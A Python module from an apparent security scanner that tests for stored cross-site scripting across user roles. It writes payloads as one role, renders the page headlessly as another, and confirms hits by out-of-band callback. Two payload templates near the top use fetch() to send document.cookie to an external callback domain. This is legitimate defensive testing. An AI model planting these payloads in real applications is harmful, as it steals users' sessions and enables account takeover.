"""Cross-role stored XSS engine.

Flow: role A writes an XSS payload into a field -> optional trigger surfaces
the object to role B -> role B's browser renders the view headlessly (real
DOM/JS execution, via katana's ``-headless`` mode) -> an OAST callback from
that render is decisive proof the payload executed in role B's session.

Nothing here is a new primitive: it orchestrates three already-proven pieces
— ``RoleManager.request_as`` (writes as role A), ``OastCorrelator`` (the same
decisive-proof pattern ``reset_poison``/``ssrf_metadata`` use), and katana's
existing headless mode (now with a ``dom_wait_time`` knob) as the "render this
one URL and wait" mechanism.
"""

from __future__ import annotations

import logging
import tempfile
import time
from pathlib import Path
from typing import Protocol

import httpx

from ..auth import AuthError, RoleManager
from ..models import Evidence, Finding, FindingStatus, OracleType, Severity
from ..oast import OastClient, OastCorrelator
from .models import StoredXssCrossRoleConfig, StoredXssCrossRoleResult, XssFieldTarget, XssViewTarget

logger = logging.getLogger("leo.stored_xss_crossrole")

#: Two payload shapes — <img onerror> and <svg onload> — since a WAF/CSP or a
#: naive sanitizer may block one but not the other. Each gets its own OAST
#: token so we know which variant (if either) actually fired.
_PAYLOAD_TEMPLATES: tuple[str, ...] = (
    '<img src=x onerror="fetch(\'https://{domain}/?c=\'+btoa(document.cookie))">',
    '<svg onload="fetch(\'https://{domain}/?c=\'+btoa(document.cookie))"></svg>',
)


class KatanaHeadlessRunner(Protocol):
    """Render one URL headlessly with a role's session (the payload-trigger step)."""

    async def render_as(
        self, url: str, *, cookies: dict, headers: dict,
        dom_wait_time: int, timeout: int,
    ) -> None: ...


class LiveKatanaHeadlessRunner:
    """Real implementation: one-URL katana headless crawl (depth=1, short duration)."""

    async def render_as(
        self, url: str, *, cookies: dict, headers: dict,
        dom_wait_time: int, timeout: int,
    ) -> None:
        from ..scanners.katana import KatanaScanner

        with tempfile.TemporaryDirectory(prefix="leo-xss-render-") as tmp:
            await KatanaScanner().run(
                url, Path(tmp), timeout=timeout,
                headless=True, depth=1, dom_wait_time=dom_wait_time,
                crawl_duration=f"{max(dom_wait_time + 5, 10)}s",
                auth_cookies=cookies, auth_headers=headers,
            )
            # The render's SIDE EFFECT (executing our payload, firing the OAST
            # callback) is what we care about — katana's own crawl findings
            # (surface map) are irrelevant here and intentionally discarded.


class StoredXssCrossRoleScanner:
    """Tests whether role A's input renders unescaped in role B's view."""

    def __init__(
        self, roles: RoleManager, oast: OastClient,
        katana_runner: KatanaHeadlessRunner, config: StoredXssCrossRoleConfig,
    ) -> None:
        self._roles = roles
        self._oast = OastCorrelator(oast)
        self._katana = katana_runner
        self._config = config

    async def run(self, job_id: str, target: str) -> StoredXssCrossRoleResult:
        started = time.monotonic()
        if not self._config.active_enabled:
            return StoredXssCrossRoleResult(
                job_id=job_id, target=target,
                skipped_reason="writes visible-to-others content; requires "
                               "active=true + staging=true",
            )
        if not self._config.fields or not self._config.views:
            return StoredXssCrossRoleResult(
                job_id=job_id, target=target,
                skipped_reason="no field/view targets configured",
            )

        findings: list[Finding] = []
        writes, renders = 0, 0

        for field_target in self._config.fields:
            for template in _PAYLOAD_TEMPLATES:
                token, domain = self._oast.new_probe()
                payload = template.format(domain=domain)

                ok = await self._write(field_target, payload)
                writes += 1
                if not ok:
                    continue

                for view in self._config.views:
                    if view.trigger_url:
                        await self._trigger(view)
                    renders += 1
                    await self._render_view(view)

                interaction = await self._oast.confirm(token)
                if interaction is not None:
                    findings.append(self._finding(field_target, domain, interaction, template))
                    break  # one confirmed payload variant per field is enough

        return StoredXssCrossRoleResult(
            job_id=job_id, target=target, findings=findings,
            stats={"writes": writes, "renders": renders, "findings": len(findings),
                  "duration_s": round(time.monotonic() - started, 3)},
        )

    # -- internals ---------------------------------------------------------

    async def _write(self, field_target: XssFieldTarget, payload: str) -> bool:
        body = {**field_target.base_body, field_target.field: payload}
        kwargs = {"json": body} if field_target.fmt == "json" else {"data": body}
        try:
            resp = await self._roles.request_as(
                self._config.writer_role, field_target.write_method, field_target.write_url,
                timeout=self._config.request_timeout, **kwargs,
            )
        except (httpx.HTTPError, AuthError) as exc:
            logger.debug("stored_xss_crossrole write failed: %s", exc)
            return False
        return resp.status_code < 400

    async def _trigger(self, view: XssViewTarget) -> None:
        if not view.trigger_url:
            return
        kwargs = {"json": view.trigger_body} if view.trigger_body else {}
        try:
            await self._roles.request_as(
                self._config.writer_role, view.trigger_method, view.trigger_url,
                timeout=self._config.request_timeout, **kwargs,
            )
        except (httpx.HTTPError, AuthError) as exc:
            logger.debug("stored_xss_crossrole trigger failed: %s", exc)

    async def _render_view(self, view: XssViewTarget) -> None:
        try:
            session = await self._roles.get_session(self._config.viewer_role)
        except AuthError as exc:
            logger.debug("stored_xss_crossrole: viewer role session failed: %s", exc)
            return
        try:
            await self._katana.render_as(
                view.view_url, cookies=session.cookies, headers=session.headers,
                dom_wait_time=self._config.dom_wait_time, timeout=self._config.katana_timeout,
            )
        except Exception as exc:  # never let a render failure abort the probe
            logger.debug("stored_xss_crossrole render failed: %s", exc)

    def _finding(
        self, field_target: XssFieldTarget, domain: str, interaction, template: str,
    ) -> Finding:
        variant = "img-onerror" if "img" in template else "svg-onload"
        masked_domain = domain.split(".", 1)[-1]  # drop the unique token sub-label
        return Finding(
            scanner="stored_xss_crossrole", category="injection",
            target=field_target.write_url, host="", endpoint=field_target.write_url,
            name=f"Stored XSS across roles via '{field_target.field}' "
                 f"({self._config.writer_role} -> {self._config.viewer_role})",
            description=(
                f"Writing an unescaped XSS payload ('{field_target.field}' via "
                f"{field_target.write_method} {field_target.write_url}) as role "
                f"'{self._config.writer_role}' executed in role "
                f"'{self._config.viewer_role}''s browser when it rendered a view "
                f"containing that object — confirmed by an out-of-band callback "
                f"({variant} variant). This is a real cross-role account/session "
                "compromise: any low-privilege user can steal a higher-privilege "
                "user's session by simply submitting normal-looking input."
            ),
            severity=Severity.CRITICAL, cvss=Severity.CRITICAL.baseline_cvss,
            tags=["stored-xss", "cross-role", "account-takeover", "a03",
                  self._config.writer_role, self._config.viewer_role, variant],
            remediation=(
                "HTML-escape all user-supplied strings wherever they are rendered, "
                "especially in admin/staff/teacher views — never assume a field is "
                "safe because a lower-privilege UI already escapes it elsewhere. "
                "Apply a strict Content-Security-Policy as defense in depth."
            ),
            raw={"template-id": f"stored-xss-crossrole-{field_target.field}",
                 "field": field_target.field, "write_url": field_target.write_url,
                 "writer_role": self._config.writer_role,
                 "viewer_role": self._config.viewer_role, "payload_variant": variant},
            oracle_type=OracleType.OAST,
            finding_status=FindingStatus.POTENTIAL,
            evidence=Evidence(
                oast_correlation_id=interaction.correlation_id,
                oast_protocol=interaction.protocol,
                content_markers=[f"reflected-domain:{masked_domain}", variant],
            ),
        )
